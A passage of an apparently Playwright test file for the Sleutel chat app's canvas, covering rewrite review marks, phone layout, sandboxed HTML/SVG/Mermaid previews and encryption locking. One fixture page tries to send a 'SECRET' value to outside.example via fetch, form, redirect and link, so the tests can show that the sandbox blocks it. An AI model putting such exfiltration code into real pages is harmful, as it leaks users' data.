  assert.deepEqual(await review(), marked);
  await pull(id, { canvas: BUDGET });
  assert.equal(await reviews(), 0);
  assert.deepEqual((await canvasOf(id)).texts, ['total = 1']);
  // A reload drops it.
  await rewrite('Make it two', 'total = 2');
  assert.deepEqual(await review(), { name: 'Changes Sleutel made', line: '1 line added, 1 removed', rows: ['-Removed: total = 1', '+Added: total = 2'] });
  await ui.reload(); await openChat(id);
  await page.waitForSelector('#canvas .cv-head');
  assert.equal(await reviews(), 0);
  assert.deepEqual((await canvasOf(id)).texts, ['total = 1', 'total = 2']);
});

test('Keep what came shows its marks too', async () => {
  const id = await chat('say: The chat whose stopped rewrite is kept.');
  await trees(id); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  try {
    await change('Say it shorter');
    await until(async () => ((await liveText()) || '').length > 60, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
  } finally { app.model.script(null); }
  assert.equal(await reviews(), 0, 'nothing is marked while it is held');
  const came = await heldText(), lines = linesOf(came);
  await noToast();
  await heldButton('Keep what came').click();
  assert.deepEqual(await review(), { name: 'Changes Sleutel made', line: summary(lines, 1), rows: ['-Removed: ' + TREES[2], ...lines.map(l => '+Added: ' + l)] });
  assert.equal(await toastText(), updated(summary(lines, 1)));
  await noToast();
  await reviewButton('Undo').click();
  assert.deepEqual(await canvasOf(id), { vi: 2, texts: TREES, notes: NOTES });
  assert.equal(await toastText(), 'Undone: the canvas is as it was before the change.');
});

test('on a phone the panel of the changes takes at most 45% of the canvas and scrolls, and Keep and Undo are large enough to tap', async () => {
  const phone = await open(app, { viewport: { width: 390, height: 844 }, context: { hasTouch: true, isMobile: true } }), p = phone.page;
  try {
    await p.evaluate(() => window.__sl.newChat());
    await phone.say('say: The chat on a phone.'); await phone.reply();
    const id = await phone.sl(() => window.__sl.current().id);
    const L = Array.from({ length: 30 }, (_, k) => `total_${k} = ${k}`);
    await phone.sl(([id, text]) => {
      const sl = window.__sl, c = sl.app.chats.find(x => x.id === id);
      c.canvas = { title: 'sums.py', kind: 'code', lang: 'python', file: 'sums.py', open: true, vi: 0, versions: [{ text, at: Date.now(), note: 'Start' }] };
      sl.saveChats(); sl.renderAll();
    }, [id, L.join('\n')]);
    await p.waitForSelector('#canvas:not([hidden]) #cvText');
    app.model.script(r => asks(r) ? { text: L.map(l => l.replace('total', 'sum')).join('\n') } : null);
    try {
      await p.fill('#canvas [aria-label="Change request"]', 'Call them sums');
      await p.press('#canvas [aria-label="Change request"]', 'Control+Enter');     // on a phone Enter makes a new line (IMPROVE4 note 21)
      await p.waitForSelector('#canvas .cv-review', { timeout: 20000 });
    } finally { app.model.script(null); }
    const m = await p.evaluate(() => {
      const box = document.getElementById('canvas').getBoundingClientRect(), r = document.querySelector('#canvas .cv-review'), lines = r.querySelector('.cv-lines');
      const t = document.getElementById('cvText').getBoundingClientRect();
      return { canvas: box.height, panel: r.getBoundingClientRect().height, scrolls: lines.scrollHeight > lines.clientHeight + 10,
        buttons: [...r.querySelectorAll('button')].map(b => [b.textContent, Math.round(b.getBoundingClientRect().height)]),
        text: { below: t.top >= r.getBoundingClientRect().bottom - 1, high: Math.round(t.height) } };
    });
    assert.ok(m.panel <= m.canvas * 0.45 + 1, `the panel is ${m.panel} px of a canvas of ${m.canvas} px`);
    assert.ok(m.scrolls, 'its lines scroll');
    assert.deepEqual(m.buttons.map(([name]) => name), ['Keep', 'Undo']);
    assert.ok(m.buttons.every(([, h]) => h >= 40), `Keep and Undo are at least 40 px high (${JSON.stringify(m.buttons)})`);
    assert.ok(m.text.below && m.text.high >= 100, `the text box stays usable under it (${JSON.stringify(m.text)})`);
    assert.deepEqual(phone.errors.filter(e => !/Failed to load resource/.test(e)), []);
  } finally { await phone.close(); }
});

// ---- Step 4: the picture that HTML, SVG and Mermaid code draws, next to the code ----
// Before the tests that turn encryption on: the phone and the tab of the previews are devices of their own.
// A code canvas in this chat, open: { title, lang, file, text }.
const codeCanvas = (id, { title = 'page.html', lang = '', file = '', text = '' }, p = page) => p.evaluate(([id, title, lang, file, text]) => {
  const sl = window.__sl, c = sl.chats.find(x => x.id === id);
  c.canvas = { title, kind: 'code', lang, file, open: true, vi: 0, versions: [{ text, at: Date.now(), note: 'Start' }] };
  sl.saveChats(); sl.renderAll();
}, [id, title, lang, file, text]);
// The Preview of the canvas head as [name, tip, pressed, words], or null when there is none.
const previewButton = (p = page) => p.evaluate(() => {
  const b = document.querySelector('#canvas .cv-head [data-key="preview"]');
  return b && [b.getAttribute('aria-label'), b.title, b.getAttribute('aria-pressed'), b.textContent];
});
const togglePreview = (p = page) => p.click('#canvas .cv-head [data-key="preview"]');
// The cards and frames of the preview in the canvas.
const cards = (p = page) => p.locator('#canvas .cv-preview .vis').count();
// What fn gives for the still page of the canvas preview, read from Sleutel's page as Sleutel reads it; null while the
// frame has not loaded it, or when its page runs its scripts (an origin of its own).
async function stillPage(fn, p = page) {
  const doc = await p.evaluateHandle(() => { const f = document.querySelector('#canvas .vis-frame'), d = f && f.contentDocument; return d && f.contentWindow.location.href === 'about:srcdoc' ? d : null; });
  try { return await doc.evaluate(fn); } finally { await doc.dispose(); }
}
const frameSandbox = (p = page) => p.evaluate(() => { const f = document.querySelector('#canvas .vis-frame'); return f && f.getAttribute('sandbox'); });
const cardButton = (name, p = page) => p.locator('#canvas .cv-preview .vis .code-tools button', { hasText: new RegExp(`^${name}$`) });
const PAGE_HTML = '<!doctype html><html><body><h1 id="t">A page</h1>\n</body></html>';
const SVG = '<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><text x="4" y="24">An svg</text></svg>';

test('a code canvas of HTML, SVG or Mermaid has a Preview; a document and other code have none', async () => {
  const id = await chat('say: The chat whose canvas draws.');
  const drawn = [
    { file: 'site/index.html', text: PAGE_HTML }, { file: 'old.HTM', text: PAGE_HTML }, { lang: 'svg', text: SVG }, { lang: 'mermaid', text: 'graph TD; A-->B' },
    { file: 'flow.mmd', text: 'graph TD; A-->B' }, { lang: 'xml', text: '  ' + SVG }, { lang: 'HTML', text: PAGE_HTML }, { file: 'logo.svg', text: SVG },
  ];
  for (const c of drawn) {
    await codeCanvas(id, c); await page.waitForSelector('#canvas .cv-head');
    assert.deepEqual(await previewButton(), ['Preview', 'Preview', 'false', 'Preview'], JSON.stringify(c));
    assert.equal(await cards(), 0, 'off at first');
  }
  for (const c of [{ lang: 'python', file: 'budget.py', text: 'total = 1' }, { lang: 'xml', text: '<note>Not a drawing</note>' }, { lang: 'css', text: 'p{}' }]) {
    await codeCanvas(id, c); await page.waitForSelector('#canvas .cv-head');
    assert.equal(await previewButton(), null, JSON.stringify(c));
  }
  // A document keeps its own Edit and Preview, which shows its text as it reads.
  await setCanvas(id, '# Trees\n\nThey grow.'); await page.waitForSelector('#canvas .cv-head');
  assert.equal(await previewButton(), null);
  assert.equal(await page.locator('#canvas .cv-head [data-key="view"]').count(), 1);
  assert.equal(await page.locator('#canvas .vis').count(), 0);
});

test('the preview follows the typing after a pause and leaves the box as it is', async () => {
  const id = await chat('say: The chat whose page is previewed.');
  await codeCanvas(id, { file: 'page.html', lang: 'html', text: PAGE_HTML }); await page.waitForSelector('#canvas #cvText');
  await togglePreview();
  assert.deepEqual(await previewButton(), ['Preview', 'Preview', 'true', 'Preview']);
  assert.equal(await focused(), 'Preview', 'the button keeps the focus');
  assert.equal(await page.locator('#canvas .cv-preview .vis .vis-frame').count(), 1);
  const place = await page.evaluate(() => {
    const t = document.getElementById('cvText').getBoundingClientRect(), v = document.querySelector('#canvas .cv-preview .vis').getBoundingClientRect();
    return { under: v.top >= t.bottom - 1, high: [Math.round(t.height), Math.round(v.height)] };
  });
  assert.ok(place.under, `the card is under the text box (${JSON.stringify(place)})`);
  assert.equal(await until(() => stillPage(d => d && d.getElementById('t') && d.getElementById('t').textContent), 'the page in the preview').then(() => stillPage(d => d.getElementById('t').textContent)), 'A page');
  assert.equal(await frameSandbox(), 'allow-same-origin', 'a page starts still');
  // Typed before </body>: the preview takes it from the box once the typing pauses, and the box is not drawn again.
  const at = PAGE_HTML.indexOf('</body>'), typed = '<p id="x">Typed</p>';
  await page.evaluate(at => { const t = document.getElementById('cvText'); t.dataset.old = '1'; t.focus(); t.setSelectionRange(at, at); }, at);
  await page.keyboard.type(typed, { delay: 20 });
  await sleep(400);
  assert.equal(await stillPage(d => d && !!d.getElementById('x')), false, 'not while the typing has just paused');
  await until(() => stillPage(d => d && !!d.getElementById('x')), 'the typed paragraph in the preview', 1500);
  assert.equal(await stillPage(d => d.getElementById('x').textContent), 'Typed');
  assert.deepEqual(await page.evaluate(() => { const t = document.activeElement; return [t.id, t.dataset.old, t.selectionStart, t.selectionEnd, t.value]; }),
    ['cvText', '1', at + typed.length, at + typed.length, PAGE_HTML.slice(0, at) + typed + PAGE_HTML.slice(at)], 'the focus and the caret stay in the box, which was not drawn again');
  assert.equal(await page.locator('#canvas .cv-preview .vis').count(), 1, 'one card, drawn anew in its place');
  // When the focus went on to a button of the card before the preview followed, it is on that button of the new card.
  await page.evaluate(() => { document.querySelector('#canvas .vis-frame').dataset.old = '1'; });
  await page.keyboard.type('!');
  await cardButton('Code').focus();
  await page.waitForFunction(() => { const f = document.querySelector('#canvas .vis-frame'); return f && !f.dataset.old; }, null, { timeout: 3000 });
  assert.deepEqual(await page.evaluate(() => [document.activeElement.textContent, !!document.activeElement.closest('#canvas .cv-preview .vis')]), ['Code', true]);
  // Its Code button folds the box of the code away, and the preview takes the body; again, and the box is back.
  await cardButton('Code').click();
  assert.equal(await page.isVisible('#cvText'), false);
  const whole = await page.evaluate(() => [document.querySelector('#canvas .cv-body').clientHeight, document.querySelector('#canvas .cv-preview').getBoundingClientRect().height]);
  assert.ok(Math.abs(whole[0] - whole[1]) <= 2, `the preview takes the body: ${whole}`);
  await cardButton('Code').click();
  assert.equal(await page.isVisible('#cvText'), true);
  await togglePreview();
  assert.deepEqual(await previewButton(), ['Preview', 'Preview', 'false', 'Preview']);
  assert.equal(await page.locator('#canvas .vis').count(), 0, 'no card once Preview is off');
  assert.equal(await page.locator('#canvas .cv-body > #cvText').count(), 1, 'the box fills the body again');
  assert.equal(await page.inputValue('#cvText'), PAGE_HTML.slice(0, at) + typed + '!' + PAGE_HTML.slice(at));
});

test('while a rewrite streams the preview stays as it was and in view, and shows the new version once it lands', async () => {
  const id = await chat('say: The chat whose page is rewritten in view.');
  const one = '<!doctype html><html><body><h1 id="v">One</h1>\n</body></html>';
  const two = '<!doctype html><html><body><h1 id="v">Two</h1>\n' + Array.from({ length: 30 }, (_, k) => `<p>Line ${k + 1} of the new page.</p>`).join('\n') + '\n</body></html>';
  await codeCanvas(id, { file: 'page.html', lang: 'html', text: one }); await page.waitForSelector('#canvas #cvText');
  if ((await previewButton())[2] === 'false') await togglePreview();
  await until(() => stillPage(d => d && d.getElementById('v') && d.getElementById('v').textContent === 'One'), 'the page as it is');
  app.model.script(r => asks(r) ? { text: two, pace: 60 } : null);
  try {
    await change('Make it page two');
    await until(async () => ((await liveText()) || '').length > 40, 'some of the rewrite');
    // The pane of the rewrite lies over the code; the preview is under it, in view, with the page as it was.
    const look = await page.evaluate(() => {
      const r = n => n.getBoundingClientRect(), live = r(document.querySelector('#canvas .cv-live')), code = r(document.querySelector('#canvas .cv-code'));
      const f = document.querySelector('#canvas .vis-frame'), fr = r(f), at = document.elementFromPoint(fr.left + fr.width / 2, fr.top + fr.height / 2);
      f.dataset.old = '1';
      return { inCode: live.top >= code.top - 1 && live.bottom <= code.bottom + 1 && live.left >= code.left - 1 && live.right <= code.right + 1,
        below: fr.top >= live.bottom - 1, seen: at === f, high: Math.round(fr.height) };
    });
    assert.deepEqual(look, { ...look, inCode: true, below: true, seen: true }, JSON.stringify(look));
    assert.ok(look.high > 60, `the frame is in view (${look.high} px)`);
    // Typing in the box under the pane while it streams: the preview does not follow it.
    await page.evaluate(() => { const t = document.getElementById('cvText'); t.focus(); t.setSelectionRange(t.value.indexOf('</h1>'), t.value.indexOf('</h1>')); });
    await page.keyboard.type(' and a half');
    await sleep(1200);
    assert.equal(await lives(), 1, 'still streaming');
    assert.deepEqual(await page.evaluate(() => { const f = document.querySelector('#canvas .vis-frame'); return [f.dataset.old, f.contentDocument.getElementById('v').textContent]; }), ['1', 'One'],
      'the same frame, with the page as it was');
    // Looked at Full screen, the preview stays at Full screen when the new version lands, and shows it.
    await cardButton('Full screen').click();
    await ended();
    await until(() => stillPage(d => d && d.getElementById('v') && d.getElementById('v').textContent === 'Two'), 'the new version in the preview');
    assert.equal(await page.evaluate(() => document.querySelector('#canvas .vis-frame').dataset.old), undefined, 'a frame of its own');
    assert.equal(await page.locator('#canvas .cv-preview .vis.is-max').count(), 1, 'still at Full screen');
    await cardButton('Close').click();
    assert.equal(await page.locator('#canvas .vis.is-max').count(), 0);
    assert.equal(await stillPage(d => d.querySelectorAll('p').length), 30);
    assert.deepEqual((await canvasOf(id)).notes, ['Start', 'Your edit', 'Make it page two']);
    assert.equal(await page.inputValue('#cvText'), two);
    assert.equal(await page.locator('#canvas .cv-review').count(), 1, 'the marks of the change stand above both');
    assert.ok(await page.evaluate(() => document.querySelector('#canvas .cv-review').getBoundingClientRect().bottom <= document.querySelector('#canvas .cv-code').getBoundingClientRect().top + 1));
    // Another version shown: the preview shows that one, the edit typed while the rewrite came.
    await page.click('#canvas [aria-label="Previous version"]');
    await until(() => stillPage(d => d && d.getElementById('v') && d.getElementById('v').textContent === 'One and a half'), 'the version before in the preview');
  } finally { app.model.script(null); }
  await togglePreview();
});

test('a Mermaid canvas draws its diagram', async t => {
  const MERMAID = 'https://cdnjs.cloudflare.com/ajax/libs/mermaid/10.9.1/mermaid.min.js';
  if (!fs.existsSync(path.join(CDN, encodeURIComponent(MERMAID)))) {
    const got = await fromCdn(MERMAID, 15000).catch(() => null);
    if (!got || got.status !== 200) return t.skip('mermaid cannot be fetched from its CDN');
  }
  const id = await chat('say: The chat whose diagram is drawn.');
  await codeCanvas(id, { title: 'flow.mmd', lang: 'mermaid', file: 'flow.mmd', text: 'graph TD; Start-->Done' }); await page.waitForSelector('#canvas #cvText');
  await togglePreview();
  // Mermaid draws with its code, as in a reply: only its own and Sleutel's scripts, in a frame that sees nothing of Sleutel.
  assert.equal(await frameSandbox(), 'allow-scripts');
  assert.equal(await cardButton('Run scripts').count(), 0);
  const frame = await (await page.locator('#canvas .vis-frame').elementHandle()).contentFrame();
  await until(() => frame.evaluate(() => !!document.querySelector('pre.mermaid svg')).catch(() => false), 'the diagram', 30000);
  assert.match(await frame.evaluate(() => document.querySelector('pre.mermaid svg').textContent), /Start[\s\S]*Done/);
  await togglePreview();
});

test('on a phone the code and its preview each take half of the canvas, and Preview is an icon with its name', async () => {
  const phone = await open(app, { viewport: { width: 390, height: 844 }, context: { hasTouch: true, isMobile: true } }), p = phone.page;
  try {
    await p.evaluate(() => window.__sl.newChat());
    await phone.say('say: The chat on a phone that draws.'); await phone.reply();
    const id = await phone.sl(() => window.__sl.current().id);
    await codeCanvas(id, { file: 'page.html', lang: 'html', text: PAGE_HTML }, p);
    await p.waitForSelector('#canvas:not([hidden]) #cvText');
    const head = () => p.evaluate(() => {
      const b = document.querySelector('#canvas .cv-head [data-key="preview"]'), s = b.querySelector('span').getBoundingClientRect();
      return { icon: s.width <= 2 && s.height <= 2, name: b.getAttribute('aria-label'), tip: b.title, pressed: b.getAttribute('aria-pressed') };
    });
    const h = await head();
    assert.deepEqual([h.icon, h.name, h.tip, h.pressed], [true, 'Preview', 'Preview', 'false'], JSON.stringify(h));
    await p.tap('#canvas .cv-head [data-key="preview"]');
    await p.waitForSelector('#canvas .cv-preview .vis-frame');
    assert.equal((await head()).pressed, 'true');
    const m = await p.evaluate(() => {
      const r = s => document.querySelector(s).getBoundingClientRect();
      return { body: r('#canvas .cv-body').height, code: r('#canvas .cv-code').height, preview: r('#canvas .cv-preview').height, top: r('#canvas .cv-code').bottom <= r('#canvas .cv-preview').top + 1,
        text: r('#cvText').height, frame: r('#canvas .vis-frame').height, wide: r('#canvas .vis').width, canvas: r('#canvas').width };
    });
    assert.ok(m.top, 'the code above, the preview under it');
    assert.ok(Math.abs(m.code - m.preview) <= 2 && Math.abs(m.code + m.preview - m.body) <= 2, `half each: ${JSON.stringify(m)}`);
    assert.ok(m.text >= 150 && m.frame >= 100, `both are usable: ${JSON.stringify(m)}`);
    assert.ok(Math.abs(m.wide - m.canvas) <= 2, `the card is as wide as the canvas: ${JSON.stringify(m)}`);
    await until(() => stillPage(d => d && !!d.getElementById('t'), p), 'the page in the preview on the phone');
    assert.deepEqual(phone.errors.filter(e => !/Failed to load resource/.test(e)), []);
  } finally { await phone.close(); }
});

// A tab of its own for the previews that reach out or run a script: what the browser says of those (a still page's
// script that does not run, a picture refused) stays out of the errors of the other tests. It keeps every request of
// the tab, with the frame it came from; every sandbox given to a frame (recordFrames); and every request for a host
// that is not Sleutel's own, a CDN or a font host of the preview's policy, which is answered here, never sent out.
const ALLOWED = ['cdnjs.cloudflare.com', 'cdn.jsdelivr.net', 'fonts.googleapis.com', 'fonts.gstatic.com'];
// The hosts of the services, which lib.js sends to the pretend models: Sleutel's own calls, not the preview's.
const SERVICES = ['api.anthropic.com', 'api.openai.com', 'api.deepseek.com', 'generativelanguage.googleapis.com', 'openrouter.ai'];
function recordFrames() {
  if (window !== top) return;
  const log = window.__frames = [], helper = v => /sleutelFrame/.test(String(v));
  const P = HTMLIFrameElement.prototype, E = Element.prototype, srcdoc = Object.getOwnPropertyDescriptor(P, 'srcdoc'), setAttr = E.setAttribute;
  Object.defineProperty(P, 'srcdoc', { ...srcdoc, set(v) { log.push({ page: true, sandbox: this.getAttribute('sandbox'), helper: helper(v) }); srcdoc.set.call(this, v); } });
  E.setAttribute = function (name, v) {
    if (this instanceof HTMLIFrameElement && String(name).toLowerCase() === 'sandbox') log.push({ sandbox: String(v) });
    if (this instanceof HTMLIFrameElement && String(name).toLowerCase() === 'srcdoc') log.push({ page: true, sandbox: this.getAttribute('sandbox'), helper: helper(v) });
    return setAttr.call(this, name, v);
  };
  new MutationObserver(rs => { for (const r of rs) {
    if (r.type === 'attributes') log.push({ sandbox: r.oldValue, was: true });
    else for (const n of r.addedNodes) if (n.nodeType === 1) { if (n.tagName === 'IFRAME') log.push({ sandbox: n.getAttribute('sandbox'), came: true }); n.querySelectorAll('iframe').forEach(f => log.push({ sandbox: f.getAttribute('sandbox'), came: true })); }
  } }).observe(document, { subtree: true, childList: true, attributes: true, attributeFilter: ['sandbox'], attributeOldValue: true });
  // What the page of a preview that runs says it could do (the test page posts it).
  addEventListener('message', e => { if (e.data && e.data.canvasProbe) (window.__probes = window.__probes || []).push(e.data.canvasProbe); });
}
async function previewTab() {
  if (pv) return pv;
  pv = await open(app);
  const own = new URL(app.url).host, other = u => /^https?:$/.test(u.protocol) && u.host !== own && !ALLOWED.includes(u.hostname) && !SERVICES.includes(u.hostname);
  Object.assign(pv, { asked: [], failed: [], reached: [] });
  pv.ctx.on('request', r => { let top = true; try { top = r.frame() === r.frame().page().mainFrame(); } catch {} pv.asked.push({ url: r.url(), top }); });
  pv.ctx.on('requestfailed', r => pv.failed.push([r.url(), (r.failure() || {}).errorText || '']));
  await pv.ctx.route(other, r => { pv.reached.push(r.request().url()); return r.fulfill({ status: 404, body: '' }); });
  await pv.ctx.addInitScript(recordFrames); await pv.reload();
  return pv;
}
// A chat with a code canvas put in the tab as if it had been stored, and opened; gives its id.
let pn = 0;
const putCanvas = (t, canvas) => t.sl(([id, canvas]) => {
  const sl = window.__sl, at = Date.now();
  sl.chats.push({ id, title: 'Canvas ' + id, titled: true, createdAt: at, updatedAt: at, messages: [{ role: 'user', content: [{ type: 'text', text: 'Make a page.' }] }],
    canvas: { open: true, vi: 0, kind: 'code', ...canvas, versions: [{ text: canvas.text, at, note: 'Start' }] } });
  delete sl.chats[sl.chats.length - 1].canvas.text;
  sl.saveChats(); sl.openChat(id);
  return id;
}, ['cvp' + (++pn) + Date.now().toString(36), canvas]);
// What the browser says of what the tests of the preview tab do on purpose: the scripts of a still page that it does
// not run, and its refresh; what the policy of the preview refuses (a picture, a stylesheet, a script, a fetch of
// another site, the base of the page, a frame of another site, a form); a link out of the frame, and a pop-up.
const SAID = [/^Blocked script execution in 'about:srcdoc' because the document's frame is sandboxed and the 'allow-scripts' permission is not set\.$/,
  /^Refused to execute the redirect specified via '<meta http-equiv='refresh' content='\.\.\.'>'\. The document is sandboxed, and the 'allow-scripts' keyword is not set\.$/,
  /violates the following Content Security Policy directive/, /^Framing 'https:\/\/outside\.example\/'/, /Unsafe attempt to initiate navigation/,
  /^Blocked form submission to 'https:\/\/outside\.example\/form' because the form's frame is sandboxed and the 'allow-forms' permission is not set\.$/,
  /^Blocked opening 'https:\/\/outside\.example\/w' in a new window because the request was made in a sandboxed frame whose 'allow-popups' permission is not set\.$/,
  /^Failed to load resource/, /^Fetch API cannot load https:\/\/outside\.example\/f\?d=SECRET\. Refused to connect because it violates the document's Content Security Policy\.$/];
const OUT = '<!doctype html><html><head><base href="https://outside.example/base/">\n'
  + '<link rel="stylesheet" href="https://outside.example/style.css">\n'
  + '<style>@import url("https://outside.example/import.css"); body{font:14px sans-serif}</style>\n'
  + '<meta http-equiv="refresh" content="1;url=https://outside.example/refresh?d=SECRET">\n'
  + '</head><body><h1 id="drawn">A page that reaches out</h1>\n'
  + '<img src="https://pictures.example.org/p.png" alt=""><img src="relative.png" alt="">\n'
  + '<form action="https://outside.example/form" method="post"><input name="d" value="SECRET"></form>\n'
  + '<p><a id="top" href="https://outside.example/top?d=SECRET" target="_top">Out of the frame</a></p>\n'
  + '<script src="https://outside.example/script.js"></script>\n'
  + '<script>var r = {};\n'
  + 'try { r.parent = typeof parent.document.title } catch (e) { r.parent = "blocked" }\n'
  + 'try { r.open = window.open("https://outside.example/w") === null ? "none" : "opened" } catch (e) { r.open = "threw" }\n'
  + 'try { document.forms[0].submit(); r.form = "tried" } catch (e) { r.form = "threw" }\n'
  + 'try { document.getElementById("top").click() } catch (e) {}\n'
  + 'parent.postMessage({ canvasProbe: r }, "*");\n'
  + 'fetch("https://outside.example/f?d=SECRET").then(function () { parent.postMessage({ canvasProbe: { fetch: "went" } }, "*") }, function () { parent.postMessage({ canvasProbe: { fetch: "refused" } }, "*") });\n'
  + '</script></body></html>';

test('a preview loads nothing the page policy forbids', async () => {
  const t = await previewTab(), p = t.page, from = [t.asked.length, t.failed.length, t.reached.length], frames0 = await p.evaluate(() => window.__frames.length);
  const id = await putCanvas(t, { title: 'reach.html', lang: 'html', file: 'reach.html', text: OUT });
  await p.waitForSelector('#canvas #cvText');
  const address = p.url();
  await togglePreview(p);
  // Still: what it draws is there, nothing of it runs, and a click on its link to the top goes nowhere.
  await until(() => stillPage(d => d && !!d.getElementById('drawn'), p), 'the still page');
  assert.equal(await frameSandbox(p), 'allow-same-origin');
  const still = await (await p.locator('#canvas .vis-frame').elementHandle()).contentFrame();
  await still.locator('#top').click();
  await sleep(1500);
  assert.equal(await stillPage(d => d && !!d.getElementById('drawn'), p), true, 'the still page stays in its frame');
  assert.deepEqual(await p.evaluate(() => window.__probes || []), [], 'its script did not run');
  // With Run scripts: allow-scripts alone; Sleutel's page is out of its reach, and so are pop-ups, forms and the top.
  await cardButton('Run scripts', p).click();
  assert.equal(await frameSandbox(p), 'allow-scripts');
  await until(() => p.evaluate(() => (window.__probes || []).length >= 2), 'what the running page could do', 10000);
  const probes = await p.evaluate(() => Object.assign({}, ...window.__probes));
  assert.deepEqual(probes, { parent: 'blocked', open: 'none', form: 'tried', fetch: 'refused' });
  // Its refresh, a second later, is refused: Sleutel's page lets no frame load another site.
  await until(() => t.errors.some(e => /^Framing 'https:\/\/outside\.example\/' violates the following Content Security Policy directive: "frame-src 'none'"/.test(e)), 'the refresh to be refused', 10000);
  await sleep(500);
  // No request went out for another host: the policy refused each one before it left (Chrome lists it as failed).
  assert.deepEqual(t.reached.slice(from[2]), [], 'nothing reached another site');
  const asked = t.asked.slice(from[0]), failed = t.failed.slice(from[1]);
  // Sleutel's own calls to a service (top) are not the preview's.
  const away = asked.filter(a => { const u = new URL(a.url); return /^https?:$/.test(u.protocol) && u.host !== new URL(app.url).host && !ALLOWED.includes(u.hostname) && !(a.top && SERVICES.includes(u.hostname)); });
  // The record saw what the page asked for: the stylesheet, the @import and the picture of another site, each refused.
  for (const u of ['https://outside.example/style.css', 'https://outside.example/import.css', 'https://pictures.example.org/p.png'])
    assert.ok(failed.some(([f, why]) => f === u && why === 'csp'), `${u} was asked for and refused: ${JSON.stringify(failed)}`);
  for (const a of away) assert.ok(!a.top && failed.some(([u, why]) => u === a.url && /BLOCKED|csp|ABORTED/i.test(why)), `refused before it left: ${JSON.stringify(a)} ${JSON.stringify(failed)}`);
  // No frame ever had both sandbox tokens, and each page came into a frame that had the sandbox for it already.
  const log = await p.evaluate(f => window.__frames.slice(f), frames0);
  const both = v => /(^|\s)allow-scripts(\s|$)/i.test(v || '') && /(^|\s)allow-same-origin(\s|$)/i.test(v || '');
  assert.deepEqual(log.filter(x => both(x.sandbox)), [], 'no frame had both');
  const pages = log.filter(x => x.page);
  assert.ok(pages.length >= 2, JSON.stringify(log));
  for (const x of pages) assert.equal(x.sandbox, x.helper ? 'allow-scripts' : 'allow-same-origin', JSON.stringify(x));
  // Sleutel and its canvas are where they were.
  assert.equal(p.url(), address);
  assert.deepEqual(await p.evaluate(() => [document.querySelector('#canvas .cv-head').dataset.chat, document.getElementById('cvText').value]), [id, OUT]);
  assert.deepEqual(t.errors.filter(e => !SAID.some(r => r.test(e))), []);
  await togglePreview(p);
});

test('Run scripts holds for that very text only', async () => {
  const t = await previewTab(), p = t.page;
  const RUNS = '<!doctype html><html><body><div id="out">static</div><script>document.getElementById("out").textContent = "ran"</script>\n</body></html>';
  const id = await putCanvas(t, { title: 'runs.html', lang: 'html', file: 'runs.html', text: RUNS });
  const other = await putCanvas(t, { title: 'other.html', lang: 'html', file: 'other.html', text: RUNS });
  await p.evaluate(id => window.__sl.openChat(id), id); await p.waitForSelector('#canvas #cvText');
  if ((await previewButton(p))[2] === 'false') await togglePreview(p);
  const runs = async what => {
    await p.waitForFunction(() => { const f = document.querySelector('#canvas .vis-frame'); return f && f.getAttribute('sandbox') === 'allow-scripts'; }, null, { timeout: 5000 });
    assert.equal(await cardButton('Run scripts', p).count(), 0, what);
    const fr = await (await p.locator('#canvas .vis-frame').elementHandle()).contentFrame();
    await until(() => fr.evaluate(() => document.getElementById('out').textContent === 'ran').catch(() => false), what);
  };
  const stillNow = async what => {
    await until(() => stillPage(d => d && d.getElementById('out') && d.getElementById('out').textContent, p), what);
    assert.equal(await stillPage(d => d.getElementById('out').textContent, p), 'static', what);
    assert.equal(await frameSandbox(p), 'allow-same-origin', what);
    assert.equal(await cardButton('Run scripts', p).count(), 1, what);
  };
  await stillNow('the page starts still');
  await cardButton('Run scripts', p).click();
  await runs('after Run scripts');
  // The same text in another chat starts still; back in this chat it runs at once.
  await p.evaluate(id => window.__sl.openChat(id), other); await p.waitForSelector('#canvas .cv-preview .vis-frame');
  await stillNow('the same text in another chat');
  await p.evaluate(id => window.__sl.openChat(id), id); await p.waitForSelector('#canvas .cv-preview .vis-frame');
  await runs('the same text in its chat again');
  // A changed text starts still, with Run scripts again; back to the text that was let run, it runs at once again.
  await p.evaluate(() => { const t = document.getElementById('cvText'), at = t.value.indexOf('</body>'); t.focus(); t.setSelectionRange(at, at); });
  await p.keyboard.type('<p>More</p>');
  await p.waitForFunction(() => document.querySelector('#canvas .vis-frame').getAttribute('sandbox') === 'allow-same-origin', null, { timeout: 3000 });
  await stillNow('a changed text');
  for (let i = 0; i < '<p>More</p>'.length; i++) await p.keyboard.press('Backspace');
  await runs('the text that was let run, typed back');
  assert.deepEqual(t.errors.filter(e => !SAID.some(r => r.test(e))), []);
});

// Encryption turned on through Security › Encryption, as a person does it; Lock now; the passphrase given again.
const PASS = 'correct horse battery staple';
async function encrypt() {
  await S(() => window.__sl.openSettingsTab('security'));
  await page.click('#lockRow button.btn-primary');
  await page.fill('#ed-p1', PASS); await page.fill('#ed-p2', PASS);
  await noToast();
  await page.click('#edSave');
  await page.waitForFunction(() => document.getElementById('toast').textContent === 'Encryption is on');
}
async function lockAndUnlock() {
  await S(() => window.__sl.openSettingsTab('security'));
  await page.locator('#lockRow button', { hasText: 'Lock now' }).click();
  await page.waitForFunction(() => !!document.getElementById('unlock') && document.getElementById('unlock').open, null, { timeout: 20000 });
  await page.fill('#ulPass', PASS); await page.click('#ulGo');
  await page.waitForFunction(() => !document.getElementById('unlock').open, null, { timeout: 20000 });
}

test('a held result goes with a reload and a lock', async () => {
  const id = await chat('say: The chat whose held result goes.');
  await trees(id); await editMode();
  app.model.script(r => asks(r) ? { text: LONG, pace: 60 } : null);
  const stopWithText = async () => {
    await change('Say it shorter');
    await until(async () => ((await liveText()) || '').length > 0, 'some of the answer');
    await page.click('#canvas .cv-foot button[aria-label="Stop the change"]');
    await until(async () => await helds() === 1, 'what came, held');
  };
  try {
    await stopWithText();
    await ui.reload(); await openChat(id);
    await page.waitForSelector('#canvas .cv-head');
    assert.equal(await helds(), 0, 'not after a reload');
    assert.deepEqual((await canvasOf(id)).texts, TREES);
    await editMode();
    await stopWithText();
    await encrypt();
    await lockAndUnlock();
    await openChat(id);
    await page.waitForSelector('#canvas .cv-head');
    assert.equal(await helds(), 0, 'not after a lock');
    assert.deepEqual((await canvasOf(id)).texts, TREES, 'the canvas is as it was');
  } finally { app.model.script(null); }
});

// The chat comes anew from the server (news from another device): its canvas with another title, or another canvas.
